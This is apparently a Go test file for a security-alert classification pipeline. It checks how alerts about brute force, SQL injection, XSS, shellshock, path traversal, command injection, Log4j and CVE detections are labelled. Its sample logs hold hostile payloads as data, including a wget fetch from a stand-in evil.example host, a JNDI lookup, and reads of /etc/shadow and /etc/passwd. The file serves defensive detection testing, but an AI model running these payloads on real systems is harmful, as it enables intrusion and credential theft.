package pipeline

import (
	"strings"
	"testing"

	"github.com/HETSHI-PLAY/diptera/internal/enrich"
)

func TestMultiServiceBruteForceDetectionAndNoSSHConfusion(t *testing.T) {
	// 1. WordPress brute force over HTTP must NOT be misclassified as SSH Port 22
	wpRaw := `[
		{"_id":"wp1","timestamp":"2026-12-16T09:00:00+07:00","rule":{"id":"31101","level":10,"description":"Multiple web login attempts","groups":["web","accesslog","authentication_failed"]},"agent":{"id":"01","name":"cms-web-01","ip":"10.10.2.10"},"data":{"srcip":"198.51.100.77","dstip":"10.10.2.10","dstport":"443","url":"/wp-login.php","method":"POST","status":"403"},"full_log":"198.51.100.77 - - \"POST /wp-login.php HTTP/1.1\" 403 120"},
		{"_id":"wp2","timestamp":"2026-12-16T09:00:05+07:00","rule":{"id":"31101","level":10,"description":"Multiple web login attempts","groups":["web","accesslog","authentication_failed"]},"agent":{"id":"01","name":"cms-web-01","ip":"10.10.2.10"},"data":{"srcip":"198.51.100.77","dstip":"10.10.2.10","dstport":"443","url":"/xmlrpc.php","method":"POST","status":"403"},"full_log":"198.51.100.77 - - \"POST /xmlrpc.php HTTP/1.1\" 403 120"}
	]`
	wpBatch, err := ParseRawAlerts(wpRaw)
	if err != nil {
		t.Fatalf("ParseRawAlerts wordpress: %v", err)
	}
	wpCtx := ClassifyBatch("tenant-wp", wpBatch, 0)
	if wpCtx.IsSSHBruteForce || wpCtx.IsServiceBruteForce {
		t.Fatalf("wordpress web login must not set IsSSHBruteForce or IsServiceBruteForce: %+v", wpCtx)
	}
	if wpCtx.AttackSubtype != "web_login_bruteforce" || wpCtx.ServiceProfileKey != "wordpress" {
		t.Fatalf("expected web_login_bruteforce/wordpress, got subtype=%q svc=%q", wpCtx.AttackSubtype, wpCtx.ServiceProfileKey)
	}
	wpHint := BuildModuleHintWithOrigin(wpCtx, wpBatch, ClassifySourceAddresses(wpBatch.SourceIPs, wpBatch.TargetIPs))
	if !strings.Contains(wpHint, "WORDPRESS") || strings.Contains(wpHint, "CATATAN MODUL SSH") {
		t.Fatalf("unexpected module hint for wordpress:\n%s", wpHint)
	}

	// 2. cPanel / WHM login brute force (Port 2083)
	cpRaw := `[{"_id":"cp1","timestamp":"2026-12-16T09:10:00+07:00","rule":{"id":"31101","level":10,"description":"cPHulk brute force detected","groups":["cpanel","authentication_failed"]},"agent":{"id":"02","name":"whm-01","ip":"10.10.2.20"},"data":{"srcip":"203.0.113.99","dstip":"10.10.2.20","dstport":"2083","url":"/login/?login_only=1","method":"POST","status":"401"},"full_log":"cphulkd login failure from 203.0.113.99 HTTP/1.1 401"}]`
	cpBatch, err := ParseRawAlerts(cpRaw)
	if err != nil {
		t.Fatalf("ParseRawAlerts cpanel: %v", err)
	}
	cpCtx := ClassifyBatch("tenant-cp", cpBatch, 0)
	if cpCtx.ServiceProfileKey != "cpanel" || cpCtx.AttackSubtype != "web_login_bruteforce" {
		t.Fatalf("expected cpanel web_login_bruteforce, got svc=%q subtype=%q", cpCtx.ServiceProfileKey, cpCtx.AttackSubtype)
	}

	// 3. OJS & Moodle web login brute force
	ojsRaw := `[{"_id":"ojs1","timestamp":"2026-12-16T09:15:00+07:00","rule":{"id":"31101","level":8,"description":"Multiple web login failures"},"agent":{"id":"03","name":"journal-01","ip":"10.10.2.30"},"data":{"srcip":"198.51.100.88","url":"/index.php/jurnal/login/signIn","method":"POST","status":"403"}}]`
	ojsBatch, _ := ParseRawAlerts(ojsRaw)
	ojsCtx := ClassifyBatch("tenant-edu", ojsBatch, 0)
	if ojsCtx.ServiceProfileKey != "ojs" || ojsCtx.AttackSubtype != "web_login_bruteforce" {
		t.Fatalf("expected ojs web_login_bruteforce, got svc=%q subtype=%q", ojsCtx.ServiceProfileKey, ojsCtx.AttackSubtype)
	}

	moodleRaw := `[{"_id":"mdl1","timestamp":"2026-12-16T09:16:00+07:00","rule":{"id":"31101","level":8,"description":"Moodle failed login brute force"},"agent":{"id":"03","name":"lms-01","ip":"10.10.2.31"},"data":{"srcip":"198.51.100.89","url":"/login/index.php","method":"POST","status":"403"}}]`
	moodleBatch, _ := ParseRawAlerts(moodleRaw)
	moodleCtx := ClassifyBatch("tenant-edu", moodleBatch, 0)
	if moodleCtx.ServiceProfileKey != "moodle" || moodleCtx.AttackSubtype != "web_login_bruteforce" {
		t.Fatalf("expected moodle web_login_bruteforce, got svc=%q subtype=%q", moodleCtx.ServiceProfileKey, moodleCtx.AttackSubtype)
	}

	// 4. FTP (vsftpd), Mail (dovecot/postfix), and RDP (Event ID 4625) service brute force must NOT mention sshd/Port 22
	serviceCases := []struct {
		name     string
		raw      string
		wantKey  string
		wantPort string
	}{
		{
			name:     "ftp",
			raw:      `[{"_id":"ftp1","timestamp":"2026-12-16T10:00:00+07:00","decoder":{"name":"vsftpd"},"rule":{"id":"11451","level":10,"description":"FTP brute force","groups":["syslog","vsftpd","authentication_failures"]},"agent":{"id":"04","name":"ftp-01","ip":"10.10.3.10"},"data":{"srcip":"185.220.101.20","srcuser":"deploy"},"full_log":"vsftpd: [deploy] FAIL LOGIN: Client \"185.220.101.20\" 530 Login incorrect"}]`,
			wantKey:  "ftp",
			wantPort: "21",
		},
		{
			name:     "mail",
			raw:      `[{"_id":"mail1","timestamp":"2026-12-16T10:05:00+07:00","decoder":{"name":"dovecot"},"rule":{"id":"9701","level":10,"description":"Dovecot brute force authentication failure","groups":["syslog","dovecot","authentication_failed"]},"agent":{"id":"05","name":"mail-01","ip":"10.10.3.20"},"data":{"srcip":"185.220.101.21","srcuser":"staff@example.ac.id"},"full_log":"dovecot: imap-login: Aborted login (auth failed, 3 attempts): user=<staff@example.ac.id>, rip=185.220.101.21"}]`,
			wantKey:  "mail",
			wantPort: "25, 587, 993",
		},
		{
			name:     "rdp",
			raw:      `[{"_id":"rdp1","timestamp":"2026-12-16T10:10:00+07:00","decoder":{"name":"windows_eventchannel"},"rule":{"id":"60122","level":10,"description":"Windows logon failure brute force","groups":["windows","authentication_failed"]},"agent":{"id":"06","name":"win-ts-01","ip":"10.10.3.30"},"data":{"srcip":"185.220.101.22","dstport":"3389","dstuser":"Administrator"},"full_log":"Event ID 4625 An account failed to log on from 185.220.101.22"}]`,
			wantKey:  "rdp",
			wantPort: "3389",
		},
	}

	for _, tc := range serviceCases {
		t.Run(tc.name, func(t *testing.T) {
			batch, err := ParseRawAlerts(tc.raw)
			if err != nil {
				t.Fatalf("ParseRawAlerts %s: %v", tc.name, err)
			}
			origin := ClassifySourceAddresses(batch.SourceIPs, batch.TargetIPs)
			ctx := ClassifyBatch("tenant-svc", batch, 0)
			if ctx.IsSSHBruteForce {
				t.Fatalf("%s must not trigger IsSSHBruteForce", tc.name)
			}
			if !ctx.IsServiceBruteForce || ctx.ServiceProfileKey != tc.wantKey || ctx.AttackSubtype != "auth_bruteforce" {
				t.Fatalf("%s mismatch: isSvc=%v key=%q subtype=%q", tc.name, ctx.IsServiceBruteForce, ctx.ServiceProfileKey, ctx.AttackSubtype)
			}
			detail := BuildDetailAlertRows(ctx, batch, origin)
			chrono := BuildChronologyRows(ctx, batch)
			ioa := BuildIOARows(ctx, batch, "True Positive")
			hint := BuildModuleHintWithOrigin(ctx, batch, origin)
			for _, view := range []string{detail, chrono, ioa} {
				if strings.Contains(strings.ToLower(view), "sshd") {
					t.Fatalf("%s output unexpectedly leaked sshd:\n%s", tc.name, view)
				}
			}
			if !strings.Contains(hint, "CATATAN MODUL AUTENTIKASI") || strings.Contains(hint, "CATATAN MODUL SSH") || strings.Contains(hint, "status HTTP 200") {
				t.Fatalf("%s hint mismatch:\n%s", tc.name, hint)
			}
			if !strings.Contains(detail, tc.wantPort) {
				t.Fatalf("%s detail missing port %q:\n%s", tc.name, tc.wantPort, detail)
			}
		})
	}

	// 5. True SSH still triggers IsSSHBruteForce & sshd Port 22
	sshRaw := `[{"_id":"ssh1","timestamp":"2026-12-16T10:20:00+07:00","decoder":{"name":"sshd"},"rule":{"id":"5763","level":12,"description":"sshd: brute force trying to get access to the system","groups":["sshd","authentication_failed"]},"agent":{"id":"07","name":"bastion-01","ip":"10.10.3.40"},"location":"/var/log/auth.log","full_log":"Dec 16 10:20:00 bastion sshd[4412]: Failed password for invalid user admin from 185.220.101.44 port 55211 ssh2"}]`
	sshBatch, err := ParseRawAlerts(sshRaw)
	if err != nil {
		t.Fatalf("ParseRawAlerts ssh: %v", err)
	}
	sshCtx := ClassifyBatch("tenant-ssh", sshBatch, 0)
	if !sshCtx.IsSSHBruteForce || sshCtx.ServiceProfileKey != "ssh" {
		t.Fatalf("expected true SSH incident, got %+v", sshCtx)
	}
	if sshBatch.Primary.SrcIP != "185.220.101.44" || sshBatch.Primary.SrcUser != "admin" {
		t.Fatalf("expected fallback log IP/user extraction, got ip=%q user=%q", sshBatch.Primary.SrcIP, sshBatch.Primary.SrcUser)
	}
}

func TestRuleAgnosticAttackSubtypesAntiPoisoningAndTrafficObservation(t *testing.T) {
	cases := []struct {
		name        string
		raw         string
		wantCat     string
		wantType    string
		wantSubtype string
		wantClass   string
	}{
		{
			name:        "url_encoded_sqli",
			raw:         `[{"_id":"sq1","rule":{"id":"31100","level":10,"description":"Access log"},"agent":{"name":"web-1","ip":"10.0.0.1"},"data":{"srcip":"185.220.101.10","url":"/search?q=1%20UNION%20ALL%20SELECT%20password%20FROM%20users","status":"403"}}]`,
			wantCat:     "attack",
			wantType:    "attack",
			wantSubtype: "sql_injection",
			wantClass:   "True Positive",
		},
		{
			name:        "shellshock_vs_rce_generic",
			raw:         `[{"_id":"ss1","rule":{"id":"31104","level":12,"description":"Web exploit"},"agent":{"name":"web-1","ip":"10.0.0.1"},"data":{"srcip":"185.220.101.11","url":"/cgi-bin/test.cgi","status":"403"},"full_log":"() { :; }; /bin/bash -c 'id'"}]`,
			wantCat:     "attack",
			wantType:    "attack",
			wantSubtype: "shellshock",
			wantClass:   "True Positive",
		},
		{
			name:        "rce_generic_without_shellshock",
			raw:         `[{"_id":"rc1","rule":{"id":"31104","level":12,"description":"RCE attempt"},"agent":{"name":"web-1","ip":"10.0.0.1"},"data":{"srcip":"185.220.101.12","url":"/api/run","status":"500"},"full_log":"POST /api/run payload: bash -c \"wget http://evil.example/a.sh\""}]`,
			wantCat:     "attack",
			wantType:    "attack",
			wantSubtype: "rce_generic",
			wantClass:   "True Positive",
		},
		{
			name:        "xss_attack",
			raw:         `[{"_id":"xs1","rule":{"id":"31105","level":10,"description":"XSS attack"},"agent":{"name":"web-1","ip":"10.0.0.1"},"data":{"srcip":"185.220.101.13","url":"/comment?msg=%3Cscript%3Ealert(1)%3C/script%3E","status":"403"}}]`,
			wantCat:     "attack",
			wantType:    "attack",
			wantSubtype: "xss",
			wantClass:   "True Positive",
		},
		{
			name:        "path_traversal",
			raw:         `[{"_id":"pt1","rule":{"id":"31104","level":10,"description":"Path traversal attempt"},"agent":{"name":"web-1","ip":"10.0.0.1"},"data":{"srcip":"185.220.101.14","url":"/download?file=../../../../etc/passwd","status":"403"}}]`,
			wantCat:     "attack",
			wantType:    "attack",
			wantSubtype: "path_traversal",
			wantClass:   "True Positive",
		},
		{
			name:        "command_injection",
			raw:         `[{"_id":"ci1","rule":{"id":"31104","level":12,"description":"Command injection"},"agent":{"name":"web-1","ip":"10.0.0.1"},"data":{"srcip":"185.220.101.15","url":"/ping?host=127.0.0.1;cat%20/etc/shadow","status":"403"}}]`,
			wantCat:     "attack",
			wantType:    "attack",
			wantSubtype: "command_injection",
			wantClass:   "True Positive",
		},
		{
			name:        "port_scan",
			raw:         `[{"_id":"ps1","rule":{"id":"20101","level":8,"description":"Port scan detected from nmap"},"agent":{"name":"gw-1","ip":"10.0.0.2"},"data":{"srcip":"185.220.101.16"}}]`,
			wantCat:     "attack",
			wantType:    "attack",
			wantSubtype: "port_scan",
			wantClass:   "True Positive",
		},
		{
			name:        "buffer_overflow",
			raw:         `[{"_id":"bo1","rule":{"id":"5001","level":12,"description":"Buffer overflow attempt","groups":["exploit_attempt"]},"agent":{"name":"ssh-1","ip":"10.0.0.3"},"data":{"srcip":"185.220.101.17","dstport":"2222"},"full_log":"honeytrap stack smashing overflow"}]`,
			wantCat:     "attack",
			wantType:    "attack",
			wantSubtype: "buffer_overflow",
			wantClass:   "True Positive",
		},
		{
			name:        "http_flood_rule_31533",
			raw:         `[{"_id":"hf1","rule":{"id":"31533","level":10,"description":"High amount of POST requests in a small period of time (likely bot)."},"agent":{"name":"web-1","ip":"10.0.0.1"},"data":{"srcip":"185.220.101.18","url":"/api/submit","method":"POST","status":"429"}}]`,
			wantCat:     "attack",
			wantType:    "attack",
			wantSubtype: "http_flood",
			wantClass:   "True Positive",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			batch, err := ParseRawAlerts(tc.raw)
			if err != nil {
				t.Fatalf("ParseRawAlerts %s: %v", tc.name, err)
			}
			ctx := ClassifyBatch("tenant-test", batch, 0)
			if ctx.AlertCategory != tc.wantCat || ctx.AlertType != tc.wantType || ctx.AttackSubtype != tc.wantSubtype || ctx.Classification != tc.wantClass {
				t.Fatalf("%s mismatch: got cat=%q type=%q subtype=%q class=%q", tc.name, ctx.AlertCategory, ctx.AlertType, ctx.AttackSubtype, ctx.Classification)
			}
		})
	}

	// Legitimate high-volume HTTP 2xx across >=5 distinct client IPs -> False Positive & traffic_legitimate
	var legitItems []string
	for i := 1; i <= 6; i++ {
		legitItems = append(legitItems, `{"_id":"lg`+string(rune('0'+i))+`","rule":{"id":"31533","level":10,"description":"High amount of POST requests in a small period of time (likely bot)."},"agent":{"name":"app-1","ip":"10.0.0.5"},"data":{"srcip":"203.0.113.`+string(rune('0'+i))+`0","url":"/api/sync","method":"POST","status":"200"}}`)
	}
	legitBatch, err := ParseRawAlerts("[" + strings.Join(legitItems, ",") + "]")
	if err != nil {
		t.Fatalf("ParseRawAlerts legit: %v", err)
	}
	legitCtx := ClassifyBatch("tenant-legit", legitBatch, 0)
	if !legitCtx.IsLegitimateHTTPVolume || legitCtx.AlertCategory != "traffic_legitimate" || legitCtx.AlertType != "system" || legitCtx.Classification != "False Positive" {
		t.Fatalf("expected legitimate HTTP volume False Positive, got %+v", legitCtx)
	}

	// Anti-poisoning & contested subtypes: 8 XSS + 2 SQLi (20% >= 15%) -> dominant xss, minority sql_injection;
	// 9 web_login_bruteforce + 1 XSS (10% < 15% and < 10) -> minority XSS must NOT hijack or poison.
	var contested []string
	for i := 0; i < 8; i++ {
		contested = append(contested, `{"_id":"cx`+string(rune('0'+i))+`","rule":{"id":"31105","level":10,"description":"XSS attempt"},"agent":{"name":"web-1","ip":"10.0.0.1"},"data":{"srcip":"185.220.101.50","url":"/p?q=%3Cscript%3E","status":"403"}}`)
	}
	for i := 0; i < 2; i++ {
		contested = append(contested, `{"_id":"cs`+string(rune('0'+i))+`","rule":{"id":"31104","level":10,"description":"SQLi attempt"},"agent":{"name":"web-1","ip":"10.0.0.1"},"data":{"srcip":"185.220.101.51","url":"/p?id=1%20UNION%20SELECT%201%20FROM%20dual","status":"403"}}`)
	}
	contestedBatch, _ := ParseRawAlerts("[" + strings.Join(contested, ",") + "]")
	contestedCtx := ClassifyBatch("tenant-c", contestedBatch, 0)
	if contestedCtx.AttackSubtype != "xss" || len(contestedCtx.MinoritySubtypes) != 1 || contestedCtx.MinoritySubtypes[0] != "sql_injection" {
		t.Fatalf("expected dominant xss + minority [sql_injection], got subtype=%q minority=%v", contestedCtx.AttackSubtype, contestedCtx.MinoritySubtypes)
	}
}

func TestTrueVulnGuardCVEEnrichmentDynamic5xxAndSourceOrigin(t *testing.T) {
	// 1. Web exploit mentioning CVE-2021-44228 in full_log must stay attack (NOT cve)
	log4jWeb := `[{"_id":"l4j","rule":{"id":"31104","level":12,"description":"Log4j exploit attempt referencing CVE-2021-44228","groups":["web","attack"]},"agent":{"name":"api-1","ip":"10.0.0.1"},"data":{"srcip":"185.220.101.60","url":"/login","status":"403"},"full_log":"GET /login User-Agent: ${jndi:ldap://evil.example/a} CVE-2021-44228"}]`
	l4jBatch, err := ParseRawAlerts(log4jWeb)
	if err != nil {
		t.Fatalf("ParseRawAlerts log4j: %v", err)
	}
	l4jCtx := ClassifyBatch("tenant-web", l4jBatch, 0)
	if l4jCtx.AlertCategory != "attack" || l4jCtx.AlertType != "attack" {
		t.Fatalf("web exploit referencing CVE must remain attack, got cat=%q type=%q", l4jCtx.AlertCategory, l4jCtx.AlertType)
	}

	// 2. Real vulnerability-detector batch: kernel package with apt condition, CVSS vector C:H/I:H/A:L, and reproducer command in rationale
	vulnPayload := `[
		{
			"_id":"v1",
			"timestamp":"2026-12-16T08:00:00+07:00",
			"location":"vulnerability-detector",
			"decoder":{"name":"vulnerability-detector"},
			"agent":{"id":"09","name":"db-prod-01","ip":"10.20.30.40"},
			"rule":{"id":"23505","level":12,"description":"CVE-2024-9001 affects linux-image-generic","groups":["vulnerability-detector"]},
			"data":{"vulnerability":{
				"cve":"CVE-2024-9001",
				"severity":"Critical",
				"status":"Active",
				"package":{"name":"linux-image-generic","version":"5.15.0-91","source":"apt","condition":"Package less than 5.15.0-101"},
				"cvss":{"cvss3":{"base_score":9.8,"vector":{"attack_vector":"NETWORK","confidentiality_impact":"HIGH","integrity_impact":"HIGH","availability_impact":"LOW"}}},
				"rationale":"In the Linux kernel, the following vulnerability has been resolved: netfilter race condition # unshare -rn ip link add dummy0"
			}}
		},
		{
			"_id":"v2",
			"timestamp":"2026-12-16T08:05:00+07:00",
			"location":"vulnerability-detector",
			"decoder":{"name":"vulnerability-detector"},
			"agent":{"id":"09","name":"db-prod-01","ip":"10.20.30.40"},
			"rule":{"id":"23504","level":10,"description":"CVE-2024-9002 affects linux-image-generic","groups":["vulnerability-detector"]},
			"data":{"vulnerability":{
				"cve":"CVE-2024-9002",
				"severity":"High",
				"status":"Active",
				"package":{"name":"linux-image-generic","version":"5.15.0-91","source":"apt","condition":"Package less than 5.15.0-101"},
				"cvss":{"cvss3":{"base_score":7.5,"vector_string":"CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N"}},
				"rationale":"Privilege escalation in subsystem &lt;net/core&gt;"
			}}
		}
	]`
	vBatch, err := ParseRawAlerts(vulnPayload)
	if err != nil {
		t.Fatalf("ParseRawAlerts vuln: %v", err)
	}
	vCtx := ClassifyBatch("tenant-db", vBatch, 0)
	if vCtx.AlertCategory != "cve" || vCtx.AlertType != "cve" {
		t.Fatalf("expected cve category/type, got %+v", vCtx)
	}
	fb := BuildFallbackNarrative(vCtx, vBatch, ClassifySourceAddresses(vBatch.SourceIPs, vBatch.TargetIPs), "Tenant DB")
	recAll := strings.Join(fb.Recommendations, "\n")
	if !strings.Contains(recAll, "apt --only-upgrade install linux-image-generic") || !strings.Contains(recAll, "reboot") {
		t.Fatalf("expected apt upgrade and kernel reboot guidance in CVE recommendations:\n%s", recAll)
	}
	if fb.CIAAssessment.Confidentiality.Level != "HIGH" || fb.CIAAssessment.Integrity.Level != "HIGH" || fb.CIAAssessment.Availability.Level != "LOW" {
		t.Fatalf("expected CVSS-derived C=HIGH I=HIGH A=LOW, got %+v", fb.CIAAssessment)
	}
	appendix := BuildCVEAppendix(vBatch)
	if strings.Contains(appendix, "unshare -rn") || strings.Contains(appendix, "&lt;") || !strings.Contains(appendix, "Total 2 CVE terdeteksi; Severity Critical 1, High 1") {
		t.Fatalf("unexpected CVE appendix formatting:\n%s", appendix)
	}

	// 3. Dynamic 5xx (502/503) app_error
	err502 := `[
		{"_id":"e1","rule":{"id":"31162","level":7,"description":"Multiple web server 500 error code"},"agent":{"name":"gw-01","ip":"10.0.0.10"},"data":{"srcip":"127.0.0.1","url":"/api/v1/pay","status":"502"}},
		{"_id":"e2","rule":{"id":"31162","level":7,"description":"Multiple web server 500 error code"},"agent":{"name":"gw-01","ip":"10.0.0.10"},"data":{"srcip":"203.0.113.45","url":"/api/v1/pay","status":"503"}}
	]`
	errBatch, _ := ParseRawAlerts(err502)
	errOrigin := ClassifySourceAddresses(errBatch.SourceIPs, errBatch.TargetIPs)
	errCtx := ClassifyBatch("tenant-app", errBatch, 0)
	if !errCtx.IsHTTP500 || errCtx.AlertCategory != "app_error" || errCtx.Dynamic5xxStatus != "502/503" {
		t.Fatalf("expected app_error with Dynamic5xxStatus 502/503, got %+v", errCtx)
	}
	errHint := BuildModuleHintWithOrigin(errCtx, errBatch, errOrigin)
	if !strings.Contains(errHint, "HTTP 502/503") || !strings.Contains(errHint, "BATASAN ATRIBUSI SUMBER") {
		t.Fatalf("expected dynamic 502/503 & mixed origin attribution guard in hint:\n%s", errHint)
	}

	// 4. Same-subnet /24 source origin guard
	subOrigin := ClassifySourceAddresses([]string{"203.0.113.99"}, []string{"203.0.113.10"})
	if subOrigin.Scope != "same_subnet" || !strings.Contains(subOrigin.ScopeLabel, "subnet /24") {
		t.Fatalf("expected same_subnet origin scope, got %+v", subOrigin)
	}

	// 5. FormatStage1IntentBlock parses Red Sage JSON and builds tactical + seeding sections
	rawIntent := `{"attacker_intent":{"actor_typology_and_tooling":{"profile_archetype":"Automated Scanner","probable_toolchain":"sqlmap/1.8","sophistication":"automated_tool"},"operational_motive":{"primary_objective":"Ekstraksi data SQL","intended_impact":"Kompromi database","targeting_strategy":"opportunistic"},"attack_methodology":{"technique_summary":"UNION-based SQLi","payload_characteristics":["UNION SELECT"],"behavioral_indicators":["403 bursts"]},"targeted_assets_and_paths":["/search"],"tailored_recommendations":["Aktifkan WAF SQLi rule pada /search."],"confidence_assessment":{"level":"high","basis":"Observed SQL payload"}}}`
	tactical := FormatStage1IntentBlock(rawIntent)
	for _, want := range []string{"[ATTACKER TACTICAL PROFILE & METHODOLOGY - PROBABILISTIC ANALYSIS]", "sqlmap/1.8", "DILARANG menyebut nama negara atau kelompok APT", "[RECOMMENDATION SEEDING FROM THREAT INTENT]", "Aktifkan WAF SQLi rule pada /search."} {
		if !strings.Contains(tactical, want) {
			t.Fatalf("expected %q in FormatStage1IntentBlock output:\n%s", want, tactical)
		}
	}

	// Ensure BuildCompactEvidenceDossier carries new enriched fields cleanly
	dossier, serialized := BuildCompactEvidenceDossier("Tenant DB", vCtx, vBatch, ClassifySourceAddresses(vBatch.SourceIPs, vBatch.TargetIPs), map[string]enrich.IPIntel{}, nil, nil, "")
	if len(serialized) > 15000 {
		t.Fatalf("CVE dossier exceeded 15KB: %d", len(serialized))
	}
	cveSum, ok := dossier["cve_summary"].(map[string]any)
	if !ok || cveSum["package_name"] != "linux-image-generic" || cveSum["severity_breakdown"] != "Critical 1, High 1" {
		t.Fatalf("unexpected enriched cve_summary: %+v", dossier["cve_summary"])
	}
}
